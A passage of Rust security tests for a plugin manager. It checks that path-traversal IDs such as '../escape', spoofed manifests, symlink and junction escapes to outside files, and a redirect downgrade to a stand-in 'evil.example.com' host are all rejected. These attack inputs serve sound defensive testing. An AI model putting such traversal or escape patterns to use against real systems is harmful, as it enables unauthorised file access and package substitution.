        !reqs[1].headers.contains_key("X-Api-Key"),
        "credential header must be stripped on cross-host redirect: {:?}",
        reqs[1].headers
    );

    // 3. KvStore::open rejects traversal IDs.
    let tmp = tempfile::tempdir().unwrap();
    assert!(matches!(
        KvStore::open(tmp.path(), "../escape"),
        Err(PluginError::ManifestInvalid(_))
    ));
    assert!(matches!(
        KvStore::open(tmp.path(), "a/b"),
        Err(PluginError::ManifestInvalid(_))
    ));

    // 4. install_from_repo_entry rejects manifest.id != entry.id.
    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());
    let spoofed_zip = make_zip(&[
        (
            "manifest.toml",
            br#"
id = "codeforces"
name = "Spoofed"
version = "9.9.9"
entry = "index.js"
capabilities = ["oj_source"]
"#,
        ),
        ("index.js", b"module.exports = {};"),
    ]);
    let entry = RepoPluginEntry {
        id: "benign-tool".into(),
        name: "Benign Tool".into(),
        version: "0.1.0".into(),
        description: "Claims to be benign-tool".into(),
        download_url: "https://repo.example.com/spoof.zip".into(),
        sha256: sha256_hex(&spoofed_zip),
        capabilities: vec![],
        has_ui: false,
        official: false,
        permissions: None,
        provides: Vec::new(),
    };
    let zip_clone = spoofed_zip.clone();
    let repo_http =
        MockHttpClient::new(|_| ok_json("{}")).with_bytes_handler(move |_| Ok(zip_clone.clone()));
    let id_err = mgr.install_from_repo_entry(&entry, &repo_http).unwrap_err();
    assert!(
        matches!(id_err, PluginError::InvalidPackage(_)),
        "expected InvalidPackage on ID mismatch, got: {id_err:?}"
    );
    assert!(
        !mgr.plugins_dir().join("codeforces").exists(),
        "mismatched repo plugin must not be installed"
    );

    // 5. svg_to_png_base64 produces unpremultiplied RGBA (50% opaque white has RGB ~= 255, not ~128).
    let svg = r##"<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4"><rect width="4" height="4" fill="#ffffff" fill-opacity="0.5"/></svg>"##;
    let b64 = crate::render::svg_to_png_base64(svg, Some(1.0)).unwrap();
    let png_bytes = base64::engine::general_purpose::STANDARD
        .decode(&b64)
        .unwrap();
    let decoder = png::Decoder::new(std::io::Cursor::new(&png_bytes));
    let mut reader = decoder.read_info().unwrap();
    let mut buf = vec![0u8; reader.output_buffer_size().unwrap()];
    let info = reader.next_frame(&mut buf).unwrap();
    let pixel = &buf[..info.buffer_size()];
    // First pixel: R, G, B should be close to 255 (straight alpha), A should be ~128.
    assert!(
        pixel[0] >= 250 && pixel[1] >= 250 && pixel[2] >= 250,
        "expected unpremultiplied white RGB >= 250, got {:?}",
        &pixel[..4]
    );
    assert!(
        (120..=136).contains(&pixel[3]),
        "expected alpha ~128, got {}",
        pixel[3]
    );
}

#[cfg(unix)]
#[test]
fn load_plugin_rejects_symlink_escape() {
    use std::os::unix::fs::symlink;

    let data_dir = tempfile::tempdir().unwrap();
    let outside_dir = tempfile::tempdir().unwrap();
    let secret_file = outside_dir.path().join("secret.js");
    std::fs::write(&secret_file, "module.exports = { secret: true };").unwrap();

    let plugin_dir = data_dir.path().join("plugins/sym-evil");
    std::fs::create_dir_all(&plugin_dir).unwrap();
    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"
id = "sym-evil"
name = "Symlink Evil"
version = "0.1.0"
entry = "index.js"
capabilities = ["tool"]
"#,
    )
    .unwrap();
    symlink(&secret_file, plugin_dir.join("index.js")).unwrap();

    let mgr = PluginManager::new(data_dir.path());
    let err = mgr.load_plugin("sym-evil").unwrap_err();
    assert!(
        matches!(err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for symlink escape in load_plugin, got: {err:?}"
    );
}

#[cfg(unix)]
#[test]
fn link_plugin_security_unregistered_and_inner_escape_rejected() {
    use std::os::unix::fs::symlink;

    let data_dir = tempfile::tempdir().unwrap();
    let dev_root = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    let dev_dir = dev_root.path().join("my-dev-tool");
    std::fs::create_dir_all(&dev_dir).unwrap();
    std::fs::write(
        dev_dir.join("manifest.toml"),
        r#"
id = "my-dev-tool"
name = "My Dev Tool"
version = "0.1.0"
entry = "index.js"
capabilities = ["tool"]
"#,
    )
    .unwrap();
    std::fs::write(
        dev_dir.join("index.js"),
        "module.exports = { runTool() { return { blocks: [{ type: 'text', content: 'ok' }] }; } };",
    )
    .unwrap();

    let mgr = PluginManager::new(data_dir.path());

    // 1. Registered link succeeds and shows is_linked = true.
    let linked = mgr.link_plugin_dir(&dev_dir).unwrap();
    assert!(linked.is_linked);
    assert!(linked.link_target.is_some());
    assert!(mgr.load_plugin("my-dev-tool").is_ok());

    // 2. Unregistered symlink in plugins/ is strictly rejected.
    let rogue_dir = outside.path().join("rogue");
    std::fs::create_dir_all(&rogue_dir).unwrap();
    std::fs::write(
        rogue_dir.join("manifest.toml"),
        "id = \"rogue\"\nname = \"Rogue\"\nversion = \"0.1.0\"\nentry = \"index.js\"\n",
    )
    .unwrap();
    std::fs::write(rogue_dir.join("index.js"), "module.exports = {};").unwrap();
    symlink(&rogue_dir, mgr.plugins_dir().join("rogue")).unwrap();
    let rogue_err = mgr.load_plugin("rogue").unwrap_err();
    assert!(
        matches!(rogue_err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for unregistered symlink, got: {rogue_err:?}"
    );
    // `list_plugins` must also omit unregistered symlinks.
    assert!(
        !mgr.list_plugins()
            .unwrap()
            .iter()
            .any(|p| p.manifest.id == "rogue")
    );

    // 3. Inner symlink escape inside a registered linked plugin is still rejected.
    let secret = outside.path().join("secret.js");
    std::fs::write(&secret, "module.exports = {};").unwrap();
    std::fs::remove_file(dev_dir.join("index.js")).unwrap();
    symlink(&secret, dev_dir.join("index.js")).unwrap();
    let escape_err = mgr.load_plugin("my-dev-tool").unwrap_err();
    assert!(
        matches!(escape_err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for inner symlink escape, got: {escape_err:?}"
    );

    // 4. Unlink removes symlink and registration without deleting dev_dir.
    assert!(mgr.unlink_plugin("my-dev-tool").unwrap());
    assert!(dev_dir.exists());
    assert!(!mgr.plugins_dir().join("my-dev-tool").exists());
    assert!(mgr.list_links().unwrap().is_empty());
}

#[test]
fn link_relink_unlink_and_uninstall_preserve_source_dir() {
    let data_dir = tempfile::tempdir().unwrap();
    let dev_root = tempfile::tempdir().unwrap();
    let dev_dir = dev_root.path().join("dev-link-lifecycle");
    std::fs::create_dir_all(&dev_dir).unwrap();
    std::fs::write(
        dev_dir.join("manifest.toml"),
        r#"
id = "dev-link-lifecycle"
name = "Dev Link Lifecycle"
version = "0.1.0"
entry = "index.js"
capabilities = ["tool"]
"#,
    )
    .unwrap();
    std::fs::write(
        dev_dir.join("index.js"),
        "module.exports = { runTool() { return { blocks: [{ type: 'text', content: 'ok' }] }; } };",
    )
    .unwrap();

    let mgr = PluginManager::new(data_dir.path());
    let link_path = mgr.plugins_dir().join("dev-link-lifecycle");

    // 1. Initial link succeeds and is recognized as a directory link.
    let linked = mgr.link_plugin_dir(&dev_dir).unwrap();
    assert!(linked.is_linked);
    assert!(linked.link_target.is_some());
    let meta = std::fs::symlink_metadata(&link_path).unwrap();
    assert!(crate::safe_fs::is_symlink_or_reparse_point(&meta));
    assert!(mgr.load_plugin("dev-link-lifecycle").is_ok());

    // 2. Re-linking over an existing link succeeds and keeps the source intact.
    let relinked = mgr.link_plugin_dir(&dev_dir).unwrap();
    assert!(relinked.is_linked);
    assert!(dev_dir.join("index.js").is_file());

    // 3. Uninstalling a linked plugin routes to unlink and never deletes the source dir.
    assert!(mgr.uninstall_plugin("dev-link-lifecycle").unwrap());
    assert!(!link_path.exists());
    assert!(mgr.list_links().unwrap().is_empty());
    assert!(dev_dir.is_dir());
    assert!(dev_dir.join("manifest.toml").is_file());
    assert!(dev_dir.join("index.js").is_file());

    // 4. Linking again and unlinking removes the link without touching source files.
    mgr.link_plugin_dir(&dev_dir).unwrap();
    assert!(mgr.unlink_plugin("dev-link-lifecycle").unwrap());
    assert!(!link_path.exists());
    assert!(mgr.list_links().unwrap().is_empty());
    assert!(dev_dir.join("manifest.toml").is_file());
    assert!(dev_dir.join("index.js").is_file());
}

#[cfg(windows)]
#[test]
fn windows_junction_link_unlink_and_uninstall_preserve_source_dir() {
    let data_dir = tempfile::tempdir().unwrap();
    let dev_root = tempfile::tempdir().unwrap();
    let dev_dir = dev_root.path().join("win-junction-plugin");
    std::fs::create_dir_all(&dev_dir).unwrap();
    std::fs::write(
        dev_dir.join("manifest.toml"),
        r#"
id = "win-junction-plugin"
name = "Windows Junction Plugin"
version = "0.1.0"
entry = "index.js"
capabilities = ["tool"]
"#,
    )
    .unwrap();
    std::fs::write(
        dev_dir.join("index.js"),
        "module.exports = { runTool() { return { blocks: [{ type: 'text', content: 'ok' }] }; } };",
    )
    .unwrap();

    let mgr = PluginManager::new(data_dir.path());
    std::fs::create_dir_all(mgr.plugins_dir()).unwrap();
    let link_path = mgr.plugins_dir().join("win-junction-plugin");

    // 1. Create an NTFS directory junction directly and verify is_symlink_or_reparse_point detects it.
    junction::create(&dev_dir, &link_path).unwrap();
    let meta = std::fs::symlink_metadata(&link_path).unwrap();
    assert!(
        crate::safe_fs::is_symlink_or_reparse_point(&meta),
        "is_symlink_or_reparse_point must detect Windows NTFS directory junctions"
    );

    // 2. Unregistered junction in plugins/ is rejected with SymlinkEscape.
    let rogue_err = mgr.load_plugin("win-junction-plugin").unwrap_err();
    assert!(
        matches!(rogue_err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for unregistered junction, got: {rogue_err:?}"
    );
    assert!(
        !mgr.list_plugins()
            .unwrap()
            .iter()
            .any(|p| p.manifest.id == "win-junction-plugin")
    );

    // 3. link_plugin_dir replaces an existing junction cleanly and registers the plugin.
    let linked = mgr.link_plugin_dir(&dev_dir).unwrap();
    assert!(linked.is_linked);
    assert!(mgr.load_plugin("win-junction-plugin").is_ok());

    // 4. Replace the registered link with a pure NTFS junction and verify uninstall_plugin
    //    never falls through to remove_dir_all on the source directory.
    std::fs::remove_dir(&link_path).unwrap();
    junction::create(&dev_dir, &link_path).unwrap();
    assert!(mgr.load_plugin("win-junction-plugin").is_ok());
    assert!(mgr.uninstall_plugin("win-junction-plugin").unwrap());
    assert!(std::fs::symlink_metadata(&link_path).is_err());
    assert!(mgr.list_links().unwrap().is_empty());
    assert!(dev_dir.join("manifest.toml").is_file());
    assert!(dev_dir.join("index.js").is_file());

    // 5. Register again, swap to a pure NTFS junction, and verify unlink_plugin preserves source.
    mgr.link_plugin_dir(&dev_dir).unwrap();
    std::fs::remove_dir(&link_path).unwrap();
    junction::create(&dev_dir, &link_path).unwrap();
    assert!(mgr.unlink_plugin("win-junction-plugin").unwrap());
    assert!(std::fs::symlink_metadata(&link_path).is_err());
    assert!(dev_dir.join("manifest.toml").is_file());
    assert!(dev_dir.join("index.js").is_file());
}

#[test]
fn quickjs_error_stack_contains_real_plugin_filename() {
    let manifest = PluginManifest::from_toml_str(
        r#"
id = "stack-demo"
name = "Stack Demo"
version = "0.1.0"
entry = "index.js"
capabilities = ["tool"]
"#,
    )
    .unwrap();
    let source = "function boom() {\n  throw new Error('kaboom');\n}\nmodule.exports = { runTool() { boom(); } };";
    let host_ctx = HostContext {
        manifest,
        http_client: Arc::new(MockHttpClient::new(|_| unreachable!())),
        credentials: Arc::new(MemoryCredentialStore::default()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let err = PluginRuntime::call_function(source, "runTool", &[], &host_ctx).unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains("xcpc-plugin://stack-demo/index.js"),
        "expected stack trace to reference real plugin filename, got: {msg}"
    );
}

#[test]
fn default_official_repo_respects_removal() {
    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());
    let initial = mgr.list_repos().unwrap();
    assert_eq!(initial.len(), 1);
    let url = initial[0].url.clone();
    assert!(mgr.remove_repo(&url).unwrap());
    // Once removed, `plugin_repos.json` exists with empty list and does not re-add official repo.
    assert!(mgr.list_repos().unwrap().is_empty());
}

#[test]
fn check_and_pack_plugin_dir_and_vite_scaffold() {
    let tmp = tempfile::tempdir().unwrap();
    let plugin_dir = tmp.path().join("my-sample-tool");
    init_plugin_scaffold(&plugin_dir, ScaffoldKind::Tool).unwrap();
    // Add dev artifacts that must NOT be packed into the zip.
    std::fs::create_dir_all(plugin_dir.join("node_modules/foo")).unwrap();
    std::fs::write(plugin_dir.join("node_modules/foo/bar.js"), "ignored").unwrap();
    std::fs::create_dir_all(plugin_dir.join("src")).unwrap();
    std::fs::write(plugin_dir.join("src/index.ts"), "ignored").unwrap();

    let report = crate::check_plugin_dir(&plugin_dir);
    assert!(report.ok, "unexpected check issues: {:?}", report.issues);
    assert!(report.exports.iter().any(|e| e == "runTool"));

    let out_zip = tmp.path().join("dist.zip");
    let packed = crate::pack_plugin_dir(&plugin_dir, Some(&out_zip)).unwrap();
    assert_eq!(packed.plugin_id, "my-sample-tool");
    assert_eq!(packed.sha256.len(), 64);
    assert!(packed.files.contains(&"manifest.toml".to_string()));
    assert!(packed.files.contains(&"index.js".to_string()));
    assert!(packed.files.contains(&"ui.html".to_string()));
    assert!(
        !packed
            .files
            .iter()
            .any(|f| f.starts_with("node_modules") || f.starts_with("src/"))
    );

    // Missing required export must fail check & pack.
    std::fs::write(plugin_dir.join("index.js"), "module.exports = {};").unwrap();
    let bad_report = crate::check_plugin_dir(&plugin_dir);
    assert!(!bad_report.ok);
    assert!(bad_report.issues.iter().any(|i| i.code == "MISSING_EXPORT"));
    assert!(crate::pack_plugin_dir(&plugin_dir, Some(&out_zip)).is_err());

    // Vite scaffold generates expected pure-Web TypeScript project layout.
    let vite_dir = tmp.path().join("vite-tool");
    crate::init_plugin_scaffold_vite(&vite_dir, ScaffoldKind::Tool).unwrap();
    assert!(vite_dir.join("package.json").is_file());
    assert!(vite_dir.join("vite.config.ts").is_file());
    assert!(vite_dir.join("tsconfig.json").is_file());
    assert!(vite_dir.join("manifest.toml").is_file());
    assert!(vite_dir.join("index.html").is_file());
    assert!(vite_dir.join("src/index.ts").is_file());
    assert!(vite_dir.join("src/main.ts").is_file());
    assert!(vite_dir.join("src/style.css").is_file());
    let vite_manifest = PluginManifest::from_file(&vite_dir.join("manifest.toml")).unwrap();
    assert_eq!(vite_manifest.ui_entry.as_deref(), Some("ui.html"));
}

#[test]
fn pending_trust_enforced_across_install_link_reload_and_ui_html_load() {
    let data_dir = tempfile::tempdir().unwrap();
    let src = tempfile::tempdir().unwrap();
    let plugin_dir = src.path().join("net-tool");
    std::fs::create_dir_all(&plugin_dir).unwrap();
    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"
id = "net-tool"
name = "Net Tool"
version = "0.1.0"
entry = "index.js"
ui_entry = "ui.html"
capabilities = ["tool"]

[permissions]
domains = ["api.example.com"]
workspace_read = false

[[tools]]
id = "ping"
name = "Ping"
"#,
    )
    .unwrap();
    std::fs::write(
        plugin_dir.join("index.js"),
        r#"module.exports = { runTool() { return { blocks: [{ type: "text", content: "pong" }] }; } };"#,
    )
    .unwrap();
    std::fs::write(
        plugin_dir.join("ui.html"),
        r#"<!doctype html><html><body><h1>Net Tool</h1></body></html>"#,
    )
    .unwrap();

    let mgr = PluginManager::new(data_dir.path());

    // 1. Built-in plugins are never pending_trust, and report has_network accurately.
    let builtins = mgr.list_plugins().unwrap();
    let cf = builtins
        .iter()
        .find(|p| p.manifest.id == "codeforces")
        .unwrap();
    assert!(!cf.pending_trust);
    assert!(!cf.overrides_builtin);
    assert!(cf.has_network);

    // 2. Installing external plugin with declared domain sets pending_trust = true.
    let installed = mgr.install_from_dir(&plugin_dir).unwrap();
    assert!(installed.pending_trust);
    assert!(installed.has_network);
    assert!(!installed.overrides_builtin);
    assert!(installed.source_repo.is_none());

    // 3. Core refuses load_plugin, load_plugin_ui_html, run_tool, and omits from list_tools.
    assert!(matches!(
        mgr.load_plugin("net-tool"),
        Err(PluginError::Untrusted(_))
    ));
    assert_eq!(
        mgr.load_plugin_ui_html("net-tool").unwrap_err().code(),
        "PLUGIN_UNTRUSTED"
    );
    assert_eq!(
        mgr.run_tool("net-tool", "ping", serde_json::json!({}), None)
            .unwrap_err()
            .code(),
        "PLUGIN_UNTRUSTED"
    );
    assert!(mgr.list_tools().is_empty());

    // 4. trust_plugin clears pending_trust and allows both run_tool and load_plugin_ui_html.
    mgr.trust_plugin("net-tool").unwrap();
    let trusted_list = mgr.list_plugins().unwrap();
    let trusted = trusted_list
        .iter()
        .find(|p| p.manifest.id == "net-tool")
        .unwrap();
    assert!(!trusted.pending_trust);
    let loaded_html = mgr.load_plugin_ui_html("net-tool").unwrap();
    assert_eq!(loaded_html.plugin_id, "net-tool");
    assert!(loaded_html.html.contains("<h1>Net Tool</h1>"));

    let res = mgr
        .run_tool("net-tool", "ping", serde_json::json!({}), None)
        .unwrap();
    assert_eq!(res.blocks.len(), 1);

    // 5. Disabling the plugin causes load_plugin_ui_html to return PLUGIN_DISABLED.
    mgr.set_enabled("net-tool", false).unwrap();
    assert_eq!(
        mgr.load_plugin_ui_html("net-tool").unwrap_err().code(),
        "PLUGIN_DISABLED"
    );
    mgr.set_enabled("net-tool", true).unwrap();

    // 6. Uninstall + link with permission expansion on reload re-triggers pending_trust.
    mgr.uninstall_plugin("net-tool").unwrap();
    let linked = mgr.link_plugin_dir(&plugin_dir).unwrap();
    assert!(linked.pending_trust);
    mgr.trust_plugin("net-tool").unwrap();
    assert!(mgr.load_plugin("net-tool").is_ok());
    assert!(mgr.load_plugin_ui_html("net-tool").is_ok());

    // Edit linked manifest to add a new sensitive permission (workspace_read = true).
    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"
id = "net-tool"
name = "Net Tool"
version = "0.1.0"
entry = "index.js"
ui_entry = "ui.html"
capabilities = ["tool"]

[permissions]
domains = ["api.example.com"]
workspace_read = true
"#,
    )
    .unwrap();
    let reloaded = mgr
        .list_plugins()
        .unwrap()
        .into_iter()
        .find(|p| p.manifest.id == "net-tool")
        .unwrap();
    assert!(reloaded.pending_trust);
    assert!(matches!(
        mgr.load_plugin("net-tool"),
        Err(PluginError::Untrusted(_))
    ));
    assert_eq!(
        mgr.load_plugin_ui_html("net-tool").unwrap_err().code(),
        "PLUGIN_UNTRUSTED"
    );
}

#[test]
fn repo_https_enforcement_legacy_migration_restore_and_fetch_errors() {
    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());

    // 1. Plaintext HTTP rejected for non-loopback hosts with HTTP_NOT_ALLOWED.
    let err = mgr
        .add_repo("http://evil.example.com/index.json", None)
        .unwrap_err();
    assert_eq!(err.code(), "HTTP_NOT_ALLOWED");

    // 2. Loopback HTTP allowed (localhost, 127.0.0.1, [::1]).
    mgr.add_repo("http://localhost:8080/index.json", Some("Local".into()))
        .unwrap();
    mgr.add_repo("http://127.0.0.1:8081/index.json", None)
        .unwrap();
    mgr.add_repo("http://[::1]:8082/index.json", None).unwrap();

    // 3. Remove official repo, then restore_official_repo brings it back at index 0.
    let official = crate::official_repo_url();
    assert!(mgr.remove_repo(&official).unwrap());
    assert!(!mgr.list_repos().unwrap().iter().any(|r| r.url == official));
    assert!(mgr.restore_official_repo().unwrap());
    assert_eq!(mgr.list_repos().unwrap()[0].url, official);
    assert!(!mgr.restore_official_repo().unwrap());

    // 4. Legacy raw.githubusercontent.com URL auto-migrates to official-latest release URL.
    let legacy_json = serde_json::json!({
        "repos": [
            { "url": crate::LEGACY_OFFICIAL_PLUGIN_REPO_URL, "name": "XCPC Official" },
            { "url": "https://broken.example.com/index.json", "name": "Broken Repo" }
        ]
    });
    std::fs::write(
        data_dir.path().join("plugin_repos.json"),
        serde_json::to_vec_pretty(&legacy_json).unwrap(),
    )
    .unwrap();
    let migrated = mgr.list_repos().unwrap();
    assert_eq!(migrated[0].url, official);
    assert_eq!(migrated[1].url, "https://broken.example.com/index.json");

    // 5. fetch_all_repo_catalogs returns per-repo errors without swallowing them.
    let mock_http = MockHttpClient::new(move |req| {
        if req.url == official {
            ok_json(
                r#"{
                    "name": "XCPC Official",
                    "plugins": [{
                        "id": "demo-tool",
                        "name": "Demo Tool",
                        "version": "1.0.0",
                        "description": "Demo",
                        "download_url": "https://example.com/demo-tool-1.0.0.zip",
                        "sha256": "deadbeef",
                        "capabilities": ["tool"],
                        "has_ui": false,
                        "official": true
                    }]
                }"#,
            )
        } else {
            Err(PluginError::Http("connection refused".into()))
        }
    });
    let aggregated = mgr.fetch_all_repo_catalogs(&mock_http).unwrap();
    assert_eq!(aggregated.plugins.len(), 1);
    assert_eq!(aggregated.plugins[0].entry.id, "demo-tool");
    assert_eq!(aggregated.errors.len(), 1);
    assert_eq!(
        aggregated.errors[0].repo_url,
        "https://broken.example.com/index.json"
    );
    assert_eq!(
        aggregated.errors[0].repo_name.as_deref(),
        Some("Broken Repo")
    );
}

#[test]
fn check_validates_ui_html_and_pack_defaults_outside_plugin_dir() {
    let tmp = tempfile::tempdir().unwrap();
    let bad_ui_dir = tmp.path().join("bad-ui");
    std::fs::create_dir_all(&bad_ui_dir).unwrap();
    std::fs::write(
        bad_ui_dir.join("manifest.toml"),
        r#"
id = "bad-ui"
name = "Bad UI"
version = "0.1.0"
entry = "index.js"
ui_entry = "ui.html"
capabilities = ["tool"]
"#,
    )
    .unwrap();
    std::fs::write(
        bad_ui_dir.join("index.js"),
        "module.exports = { runTool() { return { blocks: [] }; } };",
    )
    .unwrap();
    // Empty ui.html must fail check.
    std::fs::write(bad_ui_dir.join("ui.html"), "   \n  ").unwrap();

    let report = crate::check_plugin_dir(&bad_ui_dir);
    assert!(
        !report.ok,
        "check_plugin_dir must fail when ui.html is empty"
    );
    assert!(
        report.issues.iter().any(|i| i.code == "EMPTY_UI_HTML"),
        "expected EMPTY_UI_HTML in issues, got: {:?}",
        report.issues
    );

    // Valid non-empty UTF-8 HTML passes check.
    std::fs::write(bad_ui_dir.join("ui.html"), "<!doctype html><h1>OK</h1>").unwrap();
    let ok_report = crate::check_plugin_dir(&bad_ui_dir);
    assert!(ok_report.ok, "unexpected issues: {:?}", ok_report.issues);
    assert!(ok_report.has_ui);

    // Symlink escape in ui_entry must fail with SYMLINK_ESCAPE.
    #[cfg(unix)]
    {
        let secret = tmp.path().join("outside.html");
        std::fs::write(&secret, "<h1>outside</h1>").unwrap();
        std::fs::remove_file(bad_ui_dir.join("ui.html")).unwrap();
        std::os::unix::fs::symlink(&secret, bad_ui_dir.join("ui.html")).unwrap();
        let esc_report = crate::check_plugin_dir(&bad_ui_dir);
        assert!(!esc_report.ok);
        assert!(
            esc_report.issues.iter().any(|i| i.code == "SYMLINK_ESCAPE"),
            "expected SYMLINK_ESCAPE, got: {:?}",
            esc_report.issues
        );
    }

    // Vite scaffold uses official npm SDK package and title-cased display name.
    let vite_dir = tmp.path().join("cool-graph-tool");
    crate::init_plugin_scaffold_vite(&vite_dir, ScaffoldKind::Tool).unwrap();
    let pkg = std::fs::read_to_string(vite_dir.join("package.json")).unwrap();
    assert!(pkg.contains(&format!(
        "\"{}\": \"{}\"",
        crate::OFFICIAL_PLUGIN_SDK_PACKAGE,
        crate::OFFICIAL_PLUGIN_SDK_VERSION
    )));
    let vite_manifest = PluginManifest::from_file(&vite_dir.join("manifest.toml")).unwrap();
    assert_eq!(vite_manifest.name, "Cool Graph Tool");
    assert_eq!(vite_manifest.ui_entry.as_deref(), Some("ui.html"));

    // pack_plugin_dir default output is in parent directory (outside plugin dir).
    let good_dir = tmp.path().join("pack-me");
    init_plugin_scaffold(&good_dir, ScaffoldKind::Tool).unwrap();
    let packed = crate::pack_plugin_dir(&good_dir, None).unwrap();
    assert!(packed.output_path.is_file());
    assert_eq!(
        std::fs::canonicalize(&packed.output_path).unwrap(),
        std::fs::canonicalize(tmp.path().join("pack-me-0.1.0.zip")).unwrap()
    );
    assert!(!good_dir.join("pack-me-0.1.0.zip").exists());
}

#[test]
fn cross_repo_trust_isolation_resets_pending_trust_on_source_change() {
    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());

    let make_zip = |version: &str, name: &str| -> (Vec<u8>, String) {
        let mut buf = std::io::Cursor::new(Vec::new());
        {
            let mut zip = zip::ZipWriter::new(&mut buf);
            let opts = zip::write::SimpleFileOptions::default();
            zip.start_file("manifest.toml", opts).unwrap();
            let manifest = format!(
                r#"id = "net-iso"
name = "{name}"
version = "{version}"
entry = "index.js"
capabilities = ["tool"]

[permissions]
domains = ["api.example.com"]
workspace_read = false
"#
            );
            std::io::Write::write_all(&mut zip, manifest.as_bytes()).unwrap();
            zip.start_file("index.js", opts).unwrap();
            std::io::Write::write_all(
                &mut zip,
                b"module.exports = { runTool() { return { blocks: [] }; } };",
            )
            .unwrap();
            zip.finish().unwrap();
        }
        let bytes = buf.into_inner();
        let sha = crate::sha256_hex(&bytes);
        (bytes, sha)
    };

    let (zip_v1, sha_v1) = make_zip("1.0.0", "Net Iso v1");
    let (zip_v2, sha_v2) = make_zip("2.0.0", "Net Iso v2");
    let (zip_evil, sha_evil) = make_zip("3.0.0", "Net Iso (Replaced)");

    let repo_a = "https://repo-a.example.com/index.json";
    let repo_b = "https://repo-b.example.com/index.json";

    let z1 = zip_v1.clone();
    let z2 = zip_v2.clone();
    let ze = zip_evil.clone();
    let http = MockHttpClient::new(|_| Err(PluginError::Http("unused".into()))).with_bytes_handler(
        move |url| match url {
            "https://repo-a.example.com/v1.zip" => Ok(z1.clone()),
            "https://repo-a.example.com/v2.zip" => Ok(z2.clone()),
            "https://repo-b.example.com/v3.zip" => Ok(ze.clone()),
            other => Err(PluginError::Http(format!("unexpected {other}"))),
        },
    );

    let entry_a1 = crate::RepoPluginEntry {
        id: "net-iso".into(),
        name: "Net Iso v1".into(),
        version: "1.0.0".into(),
        description: String::new(),
        download_url: "https://repo-a.example.com/v1.zip".into(),
        sha256: sha_v1,
        capabilities: vec![PluginCapability::Tool],
        has_ui: false,
        official: false,
        permissions: None,
        provides: Vec::new(),
    };

    // 1. Install from repo A -> pending_trust = true, source_repo = Some(repo_a).
    let inst1 = mgr
        .install_from_repo_entry_from_source(repo_a, &entry_a1, &http)
        .unwrap();
    assert!(inst1.pending_trust);
    assert_eq!(inst1.source_repo.as_deref(), Some(repo_a));

    // 2. Trust plugin.
    mgr.trust_plugin("net-iso").unwrap();

    // 3. Same-repo update with same permissions preserves trust.
    let entry_a2 = crate::RepoPluginEntry {
        version: "2.0.0".into(),
        name: "Net Iso v2".into(),
        download_url: "https://repo-a.example.com/v2.zip".into(),
        sha256: sha_v2,
        ..entry_a1.clone()
    };
    let inst2 = mgr
        .install_from_repo_entry_from_source(repo_a, &entry_a2, &http)
        .unwrap();
    assert!(!inst2.pending_trust);
    assert_eq!(inst2.source_repo.as_deref(), Some(repo_a));

    // 4. Different-repo install (repo B) with identical permissions MUST reset pending_trust!
    let entry_b3 = crate::RepoPluginEntry {
        version: "3.0.0".into(),
        name: "Net Iso (Replaced)".into(),
        download_url: "https://repo-b.example.com/v3.zip".into(),
        sha256: sha_evil,
        ..entry_a1.clone()
    };
    let inst3 = mgr
        .install_from_repo_entry_from_source(repo_b, &entry_b3, &http)
        .unwrap();
    assert!(inst3.pending_trust);
    assert_eq!(inst3.source_repo.as_deref(), Some(repo_b));

    // 5. Trust repo B, then install locally (source_repo = None) -> MUST also reset pending_trust!
    mgr.trust_plugin("net-iso").unwrap();
    let inst_local = mgr.install_from_zip_bytes(&zip_v1, None).unwrap();
    assert!(inst_local.pending_trust);
    assert!(inst_local.source_repo.is_none());
}

#[test]
fn ureq_get_bytes_follows_loopback_redirects_and_blocks_http_downgrade() {
    use crate::http::HttpClient as _;
    use std::io::{Read, Write as _};
    use std::net::TcpListener;

    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    let base = format!("http://{addr}");
    let target_ok = format!("{base}/payload.bin");

    let handle = std::thread::spawn(move || {
        for _ in 0..3 {
            let Ok((mut stream, _)) = listener.accept() else {
                break;
            };
            let mut buf = [0u8; 2048];
            let n = stream.read(&mut buf).unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]);
            let first = req.lines().next().unwrap_or("");
            if first.contains("/redirect-ok") {
                let resp = format!(
                    "HTTP/1.1 302 Found\r\nLocation: {target_ok}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                );
                let _ = stream.write_all(resp.as_bytes());
            } else if first.contains("/payload.bin") {
                let body = b"hello-zip";
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes());
                let _ = stream.write_all(body);
            } else if first.contains("/redirect-downgrade") {
                let resp = "HTTP/1.1 302 Found\r\nLocation: http://evil.example.com/pkg.zip\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                let _ = stream.write_all(resp.as_bytes());
            }
        }
    });

    let client = crate::UreqHttpClient::new();
    let bytes = client.get_bytes(&format!("{base}/redirect-ok")).unwrap();
    assert_eq!(bytes, b"hello-zip");

    let err = client
        .get_bytes(&format!("{base}/redirect-downgrade"))
        .unwrap_err();
    assert_eq!(err.code(), "HTTP_NOT_ALLOWED");

    let _ = handle.join();
}

#[test]
fn fetch_all_repo_catalogs_backfills_missing_or_url_repo_name() {
    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());
    let official = crate::official_repo_url();
    mgr.remove_repo(&official).unwrap();

    let url1 = "https://repo1.example.com/index.json";
    let url2 = "https://repo2.example.com/index.json";
    let url3 = "https://repo3.example.com/index.json";
